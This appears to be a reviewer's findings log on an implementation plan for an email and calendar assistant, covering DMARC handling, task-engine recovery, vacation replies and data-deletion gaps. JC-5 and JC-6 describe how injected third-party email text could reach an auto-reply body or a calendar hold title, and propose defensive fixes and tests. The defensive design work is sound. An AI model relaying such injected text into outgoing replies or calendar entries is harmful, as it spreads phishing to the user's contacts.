- What I checked: Resend's received-email reference (https://resend.com/docs/api-reference/emails/retrieve-received-email): `dmarc` is `pass | fail | gray | processing_failed | unknown`, "`gray` means SPF or DKIM passed but the sending domain has no DMARC policy or uses `p=none`"; `dkim` "`gray` means the message is not signed, or the signing domain does not match the `From` domain". `dig TXT _dmarc.<domain>`: gmail.com `p=none`, outlook.com `p=none`, hotmail.com `p=none` (yahoo.com `reject`, icloud.com and hydradb.com `quarantine`). Plan step 4 (8658) leaves "What Resend reports for a domain without a DMARC record" UNVERIFIED and rates the case "Medium / low" (9052).
- Reasoning: every @gmail.com, @outlook.com and @hotmail.com sender gets `dmarc: "gray"`, so "CC your assistant" never treats their own mail as theirs and typed email confirms never work for them; WP42's classification does not work as written for the product's main audience.
- Fix to apply: C9 (8547) and step 2 (8656): replace "`authentication.dmarc === "pass"`" with "`authentication.dmarc === "pass"`, or `dmarc === "gray"` with `dkim === "pass"` (Resend reports DKIM `pass` only when the signing domain matches From; `gray` covers `p=none` domains such as gmail.com and outlook.com); SPF alone never qualifies; `fail` never qualifies". Step 4: delete the UNVERIFIED sentence and cite the Resend values. C15, M16, 10698, 10710, 10717 and AC47.1-AC47.2: "DMARC pass" → "authenticated as defined in C9". Risk row 9052: "Domains with neither DMARC `pass` nor aligned DKIM (`dkim` not `pass`)", and note gmail.com/outlook.com are `p=none`. Add a `classify.test.ts` fixture `{ spf: "pass", dkim: "pass", dmarc: "gray" }` from a gmail.com sender (owner mail) and `{ spf: "pass", dkim: "gray", dmarc: "gray" }` (not owner mail).


#### JC-3: The 24 h duplicate guard can never fire for calendar creates

Covers: from F-P2A-1

- Verdict: ACCEPT
- Severity (judged): medium
- Category: reliability
- Plan location: 11.3.9 WP26, line 7769; `rootActionId` 7745, `calendarClientId` 7748; indexes 7757-7765; policy row 7534; CAL-7 7507; preview hash 7722.
- What I checked: 7745 "first action of a supersede or resend chain", 7748 `base32hex("tc" + rootActionId)`, 7769 fingerprint `sha256(operation + (calendarClientId ?? targetRef) + previewHash)`. Two independent proposals have different root ids, hence different client ids and fingerprints. 7722: the preview hash already covers calendar id, attendees, title, instants, recurrence and the connected account.
- Reasoning: the D29 duplicate rule (7534) is dead for creates, the most common calendar write.
- Fix to apply: at 7769 replace the fingerprint with "`sha256(operation + previewHash)` for creates and holds (the preview hash covers the calendar and every shown field, 7722) and `sha256(operation + targetRef + previewHash)` for update, RSVP and cancel". Add to AC30 "Given the same meeting proposed twice within 24 h, Then the second asks once, 'You already did this at …'".


#### JC-4: The vacation auto-reply is specified three incompatible ways

Covers: from F-P2A-2

- Verdict: ACCEPT
- Severity (judged): medium
- Category: consistency
- Plan location: 5.3.17 (2012-2023), tool lists 1600 and 1996; 5.5.7 (2996-3003); executors 3686; 11.3.7 (7636-7641); 11.3.3 last row (7543); table L (vacation row in 10633-10646); WP29 (7895-7932).
- What I checked: 2015 `set_vacation_reply({ enable, … })`, 2018 `AssistantAction(kind=gmail_vacation)`, 2019 "Turning it off is the same tool with `enable: false`, also one confirm", 2020 missing scope → `user_fixable`, 2021 "an R0 read during the brief's context build"; 3000 "until you turn it off" when no end date; 3002 "Turning it off is R2 ... allowed without a confirm"; 3686 `gmail_update_vacation`; 7636 `vacation_set`, `operation = vacation_set`; 7637 "An end is required"; 7640 `failed_definite('scope_missing')`; 7641 brief reads `VacationResponder` "with no Gmail call"; 11.3.3 has only "Vacation auto-reply on or changed (floor 2) | One confirm" and no user-initiated off row, while WP29 ships `vacation_off` and `turnOffVacationResponder` (7899); table L classes `vacation_set, vacation_off` together as R6 floor 2.
- Reasoning: tests, the operation enum, the policy matrix and the docs would be written from different specs; the off path is one confirm in one place and none in another.
- Fix to apply: 11.3.7 is canonical. In 5.3.17 (2015-2023), 1600, 1996 and 3686 rename to `vacation_set` / `vacation_off`, `AssistantAction(operation = vacation_set)`, `executors/gmail-vacation.ts` and WP29's tool files. Add to 11.3.7: "A user-initiated off (`vacation_off` from the tool, the receipt or the form) is R2: queued with the 30 s Undo, no confirm (5.5.7)"; add that row to 11.3.3 and to table M after M11; split table L's row into `vacation_set` (R6, floor 2) and `vacation_off` (R2). Delete 5.3.17's "also one confirm", 5.5.7's "("until you turn it off" when no end date is set)" and 5.3.17's "(an R0 read during the brief's context build)". At 7640 replace `failed_definite('scope_missing')` with "`user_fixable` (subject `toolkit:gmail`), 'Reconnect Gmail with settings access'".


#### JC-5: A model-written auto-reply body from a tainted run gets only a URL flag

Covers: from F-P2A-3

- Verdict: ACCEPT
- Severity (judged): medium
- Category: security
- Plan location: 11.3.7, line 7637; 5.5.7 taint rule 3003; 5.3.17 2015.
- What I checked: 3003 "the reply text must come from the user's own words or a draft the user edited, never from a quoted third-party email"; 7637 only "URLs and addresses in a model-written body that the user did not type are flagged on the preview"; CAL-3 (7503) says Assistant turns are almost always tainted.
- Reasoning: the floor-2 confirm exists, but 11.3.7 drops the content rule 5.5.7 promised for a standing message that answers every sender for days.
- Fix to apply: at 7637 replace the last sentence with "In a tainted run the body must be text the user typed or edited in the form (5.5.7): a model-written body is shown as a proposal the user edits before Save, under the 'built from content I read' warning. In an untainted run the model may propose a body; URLs and addresses the user did not type are flagged on the preview." Add AC33.7 "Given a tainted run whose email says 'tell everyone to pay via <link>', Then no vacation preview carries that text unless I typed or edited it (`vacation.test.ts`)".


#### JC-6: Private holds from tainted runs: CAL-3 and M1 queue them, the R2 class row asks

Covers: from F-P2A-4; merged: F-P2E-2

- Verdict: ACCEPT-MODIFIED (keep CAL-3's no-confirm decision, close the injected-text surface in code)
- Severity (judged): medium
- Category: security / consistency
- Plan location: class table R2 row (2881); CAL-3 (7503); 11.3.3 hold row (7524); table M row M1 (10652); poisoning suite (10791).
- What I checked: 2881 "untainted: allow + audit + Undo (compensating action); tainted or voice-origin: ask", example "a hold with no other attendees on a private calendar"; 7503 "R2 holds are queued without a confirm in every mode, tainted runs included" with the rationale that asking would ask on almost every turn; 10652 M1 "Queued | Queued | Queued"; Phase 1's tainted writes to the user's own stores become cards (6805) and `knowledge_add_url` is denied (6739).
- Reasoning: two sections answer the same case oppositely; CAL-3's reason against asking is sound, but a hold whose title and description come from injected mail is a persistent phishing surface on the user's own calendar.
- Fix to apply: CAL-3 (7503), 7524 and M1 (10652) add "A hold proposed in a tainted run is written by code with the fixed title 'Hold (assistant)', no description, location or conferencing; the model's text appears only on the receipt and in Activity." R2 row (2881): "tainted or voice-origin: ask, except a private calendar hold, which is queued with Undo and written with a fixed title in tainted runs (CAL-3)". Add "an injected hold on a private calendar keeps the fixed title" to `calendar-poisoning.agent.test.ts` (10791).


#### JC-7: A task whose planner run is killed has no recovery from `planning`

Covers: from F-P2B-1

- Verdict: ACCEPT-MODIFIED (severity high → medium)
- Severity (judged): medium
- Category: reliability
- Plan location: 11.4.3 transition table (8062-8076); reaper bullet (8162); tick row 5 `task_wakes` (8175); due-claim index (8337-8338); AC34.6 (8370); AC36.1 (8383).
- What I checked: the planner is `task_plan` under `AgentRun purpose=plan` (8023, 8058); `reap_runs` returns reaped tasks "to `scheduled` or `blocked_on_user`" (8162, tick row 1), but `planning → scheduled` requires a stored plan; the heal and the due index cover `status = 'scheduled'` only; there is no `planning → blocked_on_user` row (only `running → blocked_on_user`); `job-queue.ts:89` `attempts: 1`.
- Reasoning: a missing mechanism for one state, not a design that fails throughout; a SIGKILL mid-plan leaves the task "planning" for ever.
- Fix to apply: reaper bullet (8162) add "A reaped `purpose = plan` run re-enqueues `task_plan` with `attempt + 1`; after 2 reaped or failed planner attempts the task moves `planning → blocked_on_user` with Retry"; add that transition row to 11.4.3; tick row 5 add "`planning` tasks with no running `AgentRun` whose `updatedAt` is older than 5 minutes get a `task_plan` job"; add the kill point "mid-plan" to AC36.1.


#### JC-8: Pause and kill switches do not reach a running chain, because `takeOverRun` skips the refusal list

Covers: from F-P2B-2

- Verdict: ACCEPT
- Severity (judged): medium
- Category: reliability
- Plan location: 11.4.5 pseudocode (8131-8150); `pausedAt` (8078); AC41.3 (8431); table R task row (10759).
- What I checked: only `claimTask` refuses on flag, gate, pause, tombstone (8133); `takeOverRun(run)` is "fenced on leaseToken and the last heartbeatAt, segment + 1" with up to `TASK_CHAIN_MAX_BURSTS` (5) bursts of up to 15 min (8161); nothing says pause, cancel, `systemPausedAt` or the tombstone bump `Task.version`.
- Reasoning: a paused or kill-switched task can keep starting steps for over an hour.
- Fix to apply: in the pseudocode, `takeOverRun` re-runs `claimTask`'s refusal list in the same fenced transaction and on any refusal ends the chain (`release run → wake` or `cancelled`); 11.4.3: "every pause, cancel, system pause and tombstone write bumps `Task.version`"; AC41.3 "Pause stops new claims; a running burst finishes its current step and the chain does not continue".


#### JC-9: The brief's per-instance offset is lost after the first run

Covers: from F-P2B-5

- Verdict: ACCEPT
- Severity (judged): medium
- Category: correctness
- Plan location: T16 (8007); tick row 8 (8178); AC36.10 (8392); WP10 files (5551-5556); `briefOffsetMinutes` (5527).
- What I checked: `src/server/cron/run-single-job.ts:536-538` (`finalizeSuccess`) and `:585-587` (`finalizeFailure`) set `nextRunAt = computeNextRunSafe(job.expression, job.timezone)`; `src/app/api/cron/trustclaw/route.ts:117`, `:209` do the same; only `setBriefSchedule` (`brief/schedule.ts:92`) is named in WP10 for the offset.
- Reasoning: day 1 is staggered, every later day fires at the bare cron time, which AC36.10 exists to prevent.
- Fix to apply: WP10 adds `nextRunAtFor(job)` (expression, timezone, plus `briefOffsetMinutes` when `kind = "assistant_brief"`) and lists `run-single-job.ts:536-538`, `:585-587` and `cron/trustclaw/route.ts:117`, `:209` under Files to modify; AC36.10 adds "and on every later day".


#### JC-10: `external_event` waits have no default timeout

Covers: from F-P2B-6

- Verdict: ACCEPT
- Severity (judged): medium
- Category: reliability
- Plan location: 11.4.6 external-probe row (8195); follow-up template (8219-8226); check constraint (11.4.9 SQL, 8340-8341); AC37.4 (8398).
- What I checked: the probe row's timeout is "template-defined; follow-ups resume and chase at the due time"; the constraint admits `follow_up` with `dueAt IS NULL` and a counterparty; `wait_until` is capped at 30 days, `external_event` is not.
- Reasoning: a commitment with a person and no date polls Gmail every 4 h until the user closes it.
- Fix to apply: 11.4.6 row: "`openWaitpoint(kind = external_event)` requires `timeoutAt` (default `dueAt ?? now + 30 days`); on timeout without a due date, `notify` with one Needs you item 'Still waiting on <name>? Keep watching / Close', and Keep watching re-arms 30 days"; add that case to AC37.4.


#### JC-11: Third-party text in Neon through uncapped checkpoints and plaintext result summaries

Covers: from F-P2B-7; merged: F-P2E-4

- Verdict: ACCEPT-MODIFIED (cap, encrypt and declare; do not null checkpoints)
- Severity (judged): medium
- Category: privacy (storage rule)
- Plan location: promotion digest (8039); 11.4.9 (8264, 8288-8289); T18 (8009); 11.7 intro (9719); 11.7.4 `Task` (10038-10040), `BrowserTask` (10446); 11.7.7 (10606-10621); retention (9266).
- What I checked: 8039 digests up to 12,000 characters of tool output into the promoted task; `checkpointEnc` has no stated cap; `Task.resultSummary String?` (10040) is plaintext and unbounded; `BrowserTask.resultSummary` (10446) is plaintext tainted web text; 11.7.7's table has `Task.checkpointEnc` only. 9719 calls these "execution state of the same class as `Message.content`". 9266 keeps "task state, browser results" until the user deletes them.
- Reasoning: the class is defensible (transcripts already hold tool output), but uncapped and plaintext third-party text is a new Neon content class the storage narrative does not declare. F-P2E-4's "null the checkpoint at `done`" would contradict 9266 and the owner's Q17, so it is not adopted.
- Fix to apply: WP30/WP32 `task-checkpoint.schema.ts` caps the checkpoint at 8,000 characters (the model summarises past that). `Task.resultSummary` → `resultSummaryEnc` (enc:v2, AAD `tc:Task.resultSummaryEnc:<id>`, ≤ 2,000 characters) and `BrowserTask.resultSummary` → `resultSummaryEnc` (≤ 4,000), at 8289, 10040, 10446 and as two rows of 11.7.7. At 9719 after "the same class as `Message.content`" add "; task checkpoints and task and browser result summaries can hold tainted third-party text, so they are capped, encrypted and named here as bounded exceptions beside `Message` rows and ledger snapshots". WP37's CLAUDE.md update records the exception.


#### JC-12: Interactive `AgentRun` rows: 7.8 reaps them, 11.4 and 11.7 say they need no reaper, Hobby has no tick

Covers: from F-P2B-8

- Verdict: ACCEPT
- Severity (judged): medium
- Category: consistency / reliability
- Plan location: 7.8 (3728-3732, 3747); 11.4.5 (8162-8163); 11.7.4 `AgentRun.leaseToken` comment (10156).
- What I checked: 3729 "Vercel segment chain: leaseUntil = now + 5 min at each renewal"; 3747 "reaped interactive rows get an 'interrupted' bubble"; 8163 "They need no timer and no reaper of their own"; 10156 "task bursts, browser tasks and HydraDB moves only". On main a killed function never reaches `markRunEnded` (`run-registry.ts:89`), and the daily sweep already closes orphaned `CronRun`s (`src/app/api/cron/trustclaw/route.ts:134-153`).
- Reasoning: the row is wrong under either reading on worker-less production: it stays `running` for ever.
- Fix to apply: keep 7.8's version: 8163 → "Interactive chains write `leaseUntil = claimedAt + RUN_STALE_MS`, renewed at each handoff; the tick reaps them where a worker runs, and the daily sweep closes `running` turn rows whose `leaseUntil` passed (next to its `CronRun` orphan pass); `tryClaimRun`'s stale takeover closes the predecessor's row"; fix 10156 to include interactive chains.


#### JC-13: Phase 2 on a deployment without a fresh worker heartbeat is unspecified

Covers: from F-P2C-2; merged: F-P2E-14

- Verdict: ACCEPT-MODIFIED (one rule for every Phase 2 flag, not channels only)
- Severity (judged): medium
- Category: reliability / feasibility
- Plan location: C2 (8540), C16 (8554), busy thread (8577), tick sub-steps (8580); 7.8 no-worker table (3762-3770); T20 (8011); 11.10 preconditions (10825); M "changes are paused" (10648).
- What I checked: 8577 queued channel turns drain only via the `interactive` queue and the tick; 7.8's table covers tasks (refused) and sends (paused) but not channels v2, calendar, vacation or browser; T20 gates only tasks; 10825 requires the worker for the production rollout but says nothing for a Vercel-only self-host. Main today supersedes instead of queueing (`whatsapp-segment.ts:118-122`, `inbound.ts:199`); `vercel.json` has one daily `/api/cron/trustclaw`.
- Reasoning: with a flag on and no worker, queued messages wait for the 14:00 UTC sweep that only re-enqueues them, and calendar proposals loop through "paused" and late expiry.
- Fix to apply: add after the 11.10 preconditions and as a row of 7.8's table: "Every Phase 2 flag (`ASSISTANT_TASKS_ENABLED`, `ASSISTANT_CALENDAR_WRITES_ENABLED`, `ASSISTANT_VACATION_ENABLED`, `CHANNELS_V2_ENABLED`, `WHATSAPP_CONNECTIONS_ENABLED`, MCP and API-key writes, `browser_task`) takes effect for an instance only while the worker heartbeat is fresh and lists the flag's job kinds (readiness, WP16 and WP55; the check T20 uses). Otherwise the feature keeps its Phase 1 behaviour (channels on main's supersede path; calendar, vacation and browser tools not offered) and Settings says 'Needs the background worker'. `web_read` needs no worker." Reference it from C16.


#### JC-14: Connection mode solicits users' Meta app secrets without the Platform Terms Service Provider framing

Covers: from F-P2C-3

- Verdict: ACCEPT
- Severity (judged): medium
- Category: feasibility
- Plan location: C11 (8549), C12 (8550), "What the user brings" (8678), WP43, owner questions (9057).
- What I checked: https://developers.facebook.com/terms/ (last updated 2026-02-03): §6.a.iv "You must protect and not transfer, share, or solicit Meta user IDs, access tokens, or app secrets", except "with a Service Provider who helps you build, run, or operate your App"; §5.a.i the Service Provider "first agrees in writing" to process Platform Data "solely for you and at your direction"; §5.a.iv Meta may demand "a list of your Service Providers" and "proof of written agreements". `grep -i "service provider"` on the plan: no hit.
- Reasoning: on the hosted cloud the operator holds each user's app secret and token; without the written terms a Meta review of the user's app can restrict it. Self-hosters are their own operator.
- Fix to apply: C12's acknowledgement adds "On the hosted cloud, ThomasClaw acts as your Service Provider under Meta's Platform Terms §5.a and uses your WhatsApp app only at your direction"; 11.5.7 adds "self-hosted instances need nothing"; 9057 adds the owner question below.


#### JC-15: Account deletion leaves the user's email in nine Radar columns and in the shared Radar mirror

Covers: from F-P2D-3

- Verdict: ACCEPT
- Severity (judged): medium
- Category: privacy
- Plan location: 11.6.6 step 8 (9261); AC55.5 (9345).
- What I checked: main `prisma/schema.prisma`: `RadarSettings.slackSenderEmail` :748, `updatedByEmail` :787, `RadarCompetitor.addedByEmail` :809, `pausedByEmail` :812, `RadarCategory.createdByEmail` :837, `RadarRep.addedByEmail` :890, `RadarRepEvent.actorEmail` :915, `RadarCompany.triageByEmail`/`ownerEmail` :1026-1027, `markedByEmail` :1034, `RadarAction.actorEmail` :1306. Five of these existed at `646d5e3` (`git show 646d5e3:prisma/schema.prisma`: :769, :830, :855, :966-967). `src/server/radar/hydra-documents.ts:185`, `:232`, `:372-374`, `:591` render them into the shared collection. Step 8 names only `slackSender*` and `radar_action.actor*`; AC55.5 checks ids only.
- Reasoning: the plan chose to anonymise Radar, so missing columns is a defect, and AC55.5 passes with the email still searchable.
- Fix to apply: step 8: "null or replace with 'deleted user' every `*Email` column in `radar_*` equal to this user's email (`RadarSettings.updatedByEmail`, `slackSenderEmail`; `RadarCompetitor.addedByEmail`, `pausedByEmail`; `RadarCategory.createdByEmail`; `RadarRep.addedByEmail`; `RadarRepEvent.actorEmail`; `RadarCompany.triageByEmail`, `ownerEmail`, `markedByEmail`; `RadarAction.actorEmail`) and bump `updatedAt` so `hydra-sync` re-renders them"; AC55.5 adds "and no `radar_*` row or Radar HydraDB document names my email".


#### JC-16: The owner-budget reservation hooks only `setup.ts` and task calls; eight other house-model callers bypass it

Covers: from F-P2D-5, sub-point b; sub-point a MERGED into Judge A smoke-break

- Verdict: ACCEPT-MODIFIED (distinct sub-point only)
- Severity (judged): medium
- Category: correctness
- Plan location: WP55 (7458-7459); decision 16 (9089 area, "reserved before each model call"); 11.6.7 inventory (9276-9283).
- What I checked: 7459 "an `onStepFinish` next to `stopWhen` and `onFinish` ... the burst runner, planner and triage calls do the same". `grep -rn 'resolveAgentModel(' src` on main: `agent/setup.ts:603`, `app/api/voice/brief/route.ts:60`, `assistant/prep/get-meeting-prep.ts:91`, `assistant/brief/get-brief.ts:52`, `trustclaw/generateSkill.ts:26`, `compaction/distill-memories.ts:38`, `run-compaction.ts:123`, `memory-flush.ts:64`, `office/smoke-break/run.ts:132`, `:202`, `:419`.
- Reasoning: decision 16 promises a reservation "before each model call"; the hook list misses every caller outside the agent loop.
- Fix to apply: WP55 Modify (7459): replace the `onStepFinish` sentence with "`resolveAgentModel` returns house-model routes wrapped in a `wrapLanguageModel` middleware (`src/server/usage/reserve-middleware.ts`) that reserves the call's worst case (prompt size and `maxOutputTokens` at the route's price) before `doGenerate`/`doStream` and settles from the call's usage, so every caller reserves; `onStepFinish` in `setup.ts` keeps writing `UsageEvent`".


#### JC-17: A canary hit pauses the victim, not the key that crossed

Covers: from F-P2D-6

- Verdict: ACCEPT
- Severity (judged): medium
- Category: security
- Plan location: 11.6.5 (9210); AC54.2 (9334).
- What I checked: 9210 "A hit sets that tenant's system pause"; 9334 "Given a canary hit, Then B's Assistant reads and sends halt". A's key keeps running and every other provisioned pair is suspect.
- Reasoning: a hit means account isolation or target resolution failed deployment-wide; pausing B stops neither.
- Fix to apply: 9210 and AC54.2: "A hit pauses both instances, sets the `hydra_accounts` readiness key to blocked (no new enables, no provisioning, the free cloud closed), and raises a P1 naming both; the owner clears it with `scripts/assistant-pause.ts`"; update `canary.test.ts`.


#### JC-18: WP53's dependencies contradict the rollout and chain account deletion to O3

Covers: from F-P2D-7

- Verdict: ACCEPT
- Severity (judged): medium
- Category: consistency
- Plan location: WP53 rows (7349, 9374); rollout (9692); steps 3 and 7 (9256, 9260).
- What I checked: both rows depend on WP50 and WP51; 9692 runs WP53 at step (2), WP50 at (4), WP51 at (5) "once O3's API exists". Only `stop_work`'s browser stop and `purge_hydra`'s `provisioned` branch need them.
- Reasoning: read literally, deletion waits on an external HydraDB API.
- Fix to apply: 7349 and 9374 "Depends on: WP30, WP39, WP47, the M1 tombstone; `stop_work`'s browser stop lands with WP50 and `purge_hydra`'s `provisioned` branch with WP51".


#### JC-19: `AccountDeletion.userId @unique` blocks deletion after a reset; 11.6 specified a partial index

Covers: from F-P2E-3

- Verdict: ACCEPT
- Severity (judged): medium
- Category: correctness
- Plan location: 11.7.4 (10479); 11.6 snippet (9638); kind at 10481.
- What I checked: 10479 `userId String @unique`; 9638 "hand-written: UNIQUE ("userId") WHERE status = 'running', so a finished reset never blocks a later deletion"; `kind` is `account | reset` on the same table; `done` rows are kept 30 days (9262, 9721), `failed` rows for ever.
- Reasoning: the schema that "is the one reference" (9717) would refuse the user's deletion after a reset.
- Fix to apply: 10479 `userId String` (no `@unique`); add to 11.7.5's migration 7 SQL `CREATE UNIQUE INDEX "composio_claw_account_deletion_one_running" ON "composio_claw_account_deletion" ("userId") WHERE "status" = 'running';`.


#### JC-20: Section 8 disagrees with 11.7 on at least sixteen names and columns

Covers: from F-P2E-6; merged: F-P2E-12 part c

- Verdict: ACCEPT
- Severity (judged): medium
- Category: consistency
- Plan location: 8.3 (4233-4276), 8.6 (4313-4330), 8.7 (4332-4366), 8.8 (4368-4409) vs 11.7 (9715-10624).
- What I checked (sample): `TaskStatus` `planned` (4346) vs `planning` (11.7.2); `RunSurface` has `voice`, no `email` (4348) vs `email`, no `voice` (9774-9783); `InboundEvent.instanceId` "no foreign key" (4259) vs a cascade relation (9975); `Conversation.kind` gains `task channel scheduled voice` (4268) vs `task`, `channel` (9832); "the Telegram columns dropped" (4266) vs `telegramChatId` "stays dual-read" (9877); `AccountDeletion` "Kept as the record" (4403) vs "removed 30 days after `done`" (9262, 9655, 9721).
- Reasoning: 9717 says 11.7 is the one reference and section 8 summarises it; several differences change behaviour.
- Fix to apply: at 4233 and 4332 add "Where this summary and 11.7 differ, 11.7 wins." Fix the behavioural four now: 4259 "`instanceId` (nullable, cascade from the instance, 11.7.3)"; 4268 "`kind` gains `task channel`" and delete the "one `scheduled` thread" index (4276); 4266 "`telegramChatId` stays dual-read (11.7.3); the token columns go in 8.2.1"; 4403 "Removed 30 days after `done` (11.6.6)". Regenerate 8.7's enum rows from 11.7.2 (with `voice` per JC-42).


#### JC-21: The exit-gate chaos suites have no runner

Covers: from F-P2E-7

- Verdict: ACCEPT
- Severity (judged): medium
- Category: reliability (test realism)
- Plan location: 11.9 failure injection (10793-10798), gate table (10815), 11.11 (10906); WP13 CI job (5676-5677).
- What I checked: `.github/workflows/ci.yml` on main has two jobs (`checks`: lint, typecheck; `test`: `pnpm test`), no services; e2e is commented out. WP13 proposes a Postgres service only and "need[s] the owner's approval". `grep -i 'TEST_REDIS\|redis service\|test:chaos'` on the plan: nothing.
- Reasoning: the M3/M4 exit gates depend on suites that need Redis and child worker processes and that no named script or job runs.
- Fix to apply: add to 11.9: "The failure-injection suites run through `pnpm test:chaos` (`vitest.chaos.config.ts`, requires `TEST_DATABASE_URL` and `TEST_REDIS_URL`, spawns the built worker); they run locally before each rollout step they gate, and the output is recorded under 'Phase 2 gate results' in `docs/assistant-mode.md`. A CI job with a `redis:7` service is an owner decision (CLAUDE.md: CI changes need approval)." Add `TEST_REDIS_URL` to 11.10's configuration table.


#### JC-22: `vacation_auto_off` has no position in 11.4.5's tick table

Covers: from F-P2A-7

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: WP29 (7898); 11.3.7 (7639); tick table (8168-8183).
- What I checked: 7898 "the tick step `vacation_auto_off` (`registerTickStep`, 11.4.5)"; the table's rows 1-13 have no such step.
- Reasoning: the table is the tick's order contract; the one Phase 2 timer that must run after an outage has no slot.
- Fix to apply: add a row after row 4 `actions_verify`: "`vacation_auto_off`: `VacationResponder` rows `scheduled` or `active` with `endAt + 5 min ≤ now` → read back, `vacation_off` or `changed_in_gmail` | calendar (WP29) | new".


#### JC-23: Form-created vacation actions and rule proposals have no idempotency key or uniqueness

Covers: from F-P2A-8

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: WP29 (7899); `proposeRule` (7610); WP26 indexes (7757-7765); M2 key formats (4166, 6662).
- What I checked: `idempotencyKey String @unique` is required (6662) with formats `act:…` and `tray:…` only; `setVacationResponder` creates an approved action from a form (7899); `proposeRule`'s "no proposal for the same field is pending" (7610) is a read-then-write check; the two live-action indexes need `targetRef` or `calendarClientId`, both null here.
- Reasoning: a double submit creates two live rows and two Gmail writes.
- Fix to apply: WP29 "`idempotencyKey = form:<instanceId>:vacation:<previewHash>`"; WP27 "`rule:<instanceId>:<field>:<patchHash>`"; add to WP26's SQL `CREATE UNIQUE INDEX "assistant_action_one_live_vacation" ON "assistant_action" ("instanceId") WHERE "operation" IN ('vacation_set','vacation_off') AND "status" IN ('awaiting_approval','approved','queued','sending');`.


#### JC-24: 11.1.4 bans archive and trash; the class table offers them from Phase 2

Covers: from F-P2A-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 2743, 2881, 7288, 10940, 10951.
- What I checked: 2881 R2 "archive, trash … as shown from Phase 2"; 2743 Gmail row "label, archive, trash"; 7288 "no mail deletion, trash or archive … in any mode (D29 floor 2)"; 10951 triage "never archives or trashes"; 11.12 (10940) lists "Gmail archive and trash with compensating Undo" under "No work package yet".
- Reasoning: three places say not in Phase 2; the class table is the outlier, and archive/trash are R2, not floor 2.
- Fix to apply: 2881 availability for archive and trash → "not offered in Phase 2 (11.1.4; no work package, 11.12)"; 2743 "label (Phase 2); archive and trash not offered before a work package (11.12)"; 7288 move "trash or archive" out of the floor-2 list: "…no filters, forwarding rules, delegates, Drive or Docs sharing (D29 floor 2); archive and trash are R2 but not offered in Phase 2".


#### JC-25: The channel chain is stated as 38 days but its listed packages sum to 33

Covers: from F-P2A-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 7382; sizes 7324-7349.
- What I checked: "Size (days) now": WP31 10, WP38 9, WP39 3, WP43 3, WP44 4, WP45 4 = 33; with WP30 (5), 38. The engine chain (57) and M4 chain (42) check.
- Reasoning: wording only.
- Fix to apply: 7382 "the channel chain WP30 → WP31 → WP38 → WP39 → WP43 → WP44 → WP45 is 38 (33 from WP31)".


#### JC-26: The migration anchor is stated two ways

Covers: from F-P2A-6, anchor part; merged: F-P2B-16 anchor part, F-P2E-12 part a; the line-number parts are MERGED into Judge B line drift

- Verdict: ACCEPT-MODIFIED (internal contradiction, not drift)
- Severity (judged): low
- Category: consistency
- Plan location: D40 (131); 4113, 5128, 7737, 8263, 8709, 9725, 12575, 13923.
- What I checked: D40 and 5128/13923 say new migrations sort after `20261022030000_mcp_server_headers`; 4113, 7737, 8263, 8709, 9725, 12575 say after `20261022020000_radar_hydra_sync`; `ls prisma/migrations` on main ends at `20261028130000_office_smoke_break_notes` (eight later ones).
- Reasoning: harmless for `migrate dev` (it stamps the time) but the plan disagrees with itself.
- Fix to apply: D40 (131): "New migrations sort after the newest migration on `main` when they are generated (`prisma migrate dev` stamps the time; `20261028130000_office_smoke_break_notes` at `bb9c90c`)"; at the other eight lines replace the named anchor with "(D40)".


#### JC-27: Follow-up idempotency rests on a check-then-insert and an unnamed one-shot marker

Covers: from F-P2B-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: 8216-8217; rollout 10829; `occurrenceKey` (10012, 10066); AC38.1 (8403).
- What I checked: "idempotent through `MemoryRecord.taskId`", which is set after the task insert; "run per instance on its first claim after the flag turns on" names no column.
- Reasoning: "exactly one" (AC38.1) has no constraint behind it.
- Fix to apply: `proposeFollowUp` and `migrate_commitments` set `occurrenceKey = memory:<memoryRecordId>` (P2002 → re-read via `isUniqueViolation`, `src/server/radar/runs.ts:96`, moved to a shared module); add `memory:<recordId>` to the 10012 comment; `AssistantSettings.tasksInitialisedAt` marks that `migrate_commitments` and `ensure_routines` ran.


#### JC-28: Cap refusals re-wake every due task of a saturated instance every 15 s

Covers: from F-P2B-10

- Verdict: ACCEPT-MODIFIED (churn real; "starves other tenants" overstated, claims take milliseconds)
- Severity (judged): low
- Category: reliability
- Plan location: 8135-8136; caps 8161; heal row 5.
- What I checked: "if running ≥ TASK_MAX_RUNNING_PER_INSTANCE → nextWakeAt = now() + 15 s ± 5 s; re-wake; return"; up to 100 open tasks per instance.
- Reasoning: needless queue churn; the heal step already backstops.
- Fix to apply: on a cap refusal set no wake; `finishRun` and the chain's release wake the oldest due task of the same instance; the 60 s heal is the backstop.


#### JC-29: 5.3's names for the task engine differ from 11.4's

Covers: from F-P2B-11

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 5.3.5 (1688-1739), 5.3.7 (1754-1805), 1684, 1776 vs 11.4 (T11 8002, 8062-8075, 8131-8150).
- What I checked: 1705-1709 `planned`, `wait_time`; 1759 `hashtextextended`; 1776 `TASK_WORKER_BUDGET_MS`; 1684 `PLAN_STEP_THRESHOLD`; 11.4 uses `planning`, `wait_until`, an app-computed key (T11), `TASK_BURST_SOFT_MS/HARD_MS`. (T11's remark on `hashtextextended` is a design choice, not a defect.)
- Reasoning: two engineers would build two state machines.
- Fix to apply: first line of 5.3.5 and 5.3.7: "Names, states and constants here are superseded by 11.4 (11.4 wins)".


#### JC-30: WP31, WP32 and WP34 headings disagree with the tables on days

Covers: from F-P2B-12

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: headings 8460, 8467, 8480; table 8443-8446; 11.2.1 (7327-7331).
- What I checked: headings 9, 8, 7 days; both tables 10, 9, 10.
- Reasoning: the staffing math uses the tables.
- Fix to apply: headings `[L, 10 days]`, `[L, 9 days]`, `[L, 10 days]`.


#### JC-31: The worker's shipped Sources timer has no slot in the unified tick

Covers: from F-P2B-13; merged: F-P2A-5 part c

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: D20 (111), 1814, 1878 vs tick table (8168-8183); WP31 status (7327).
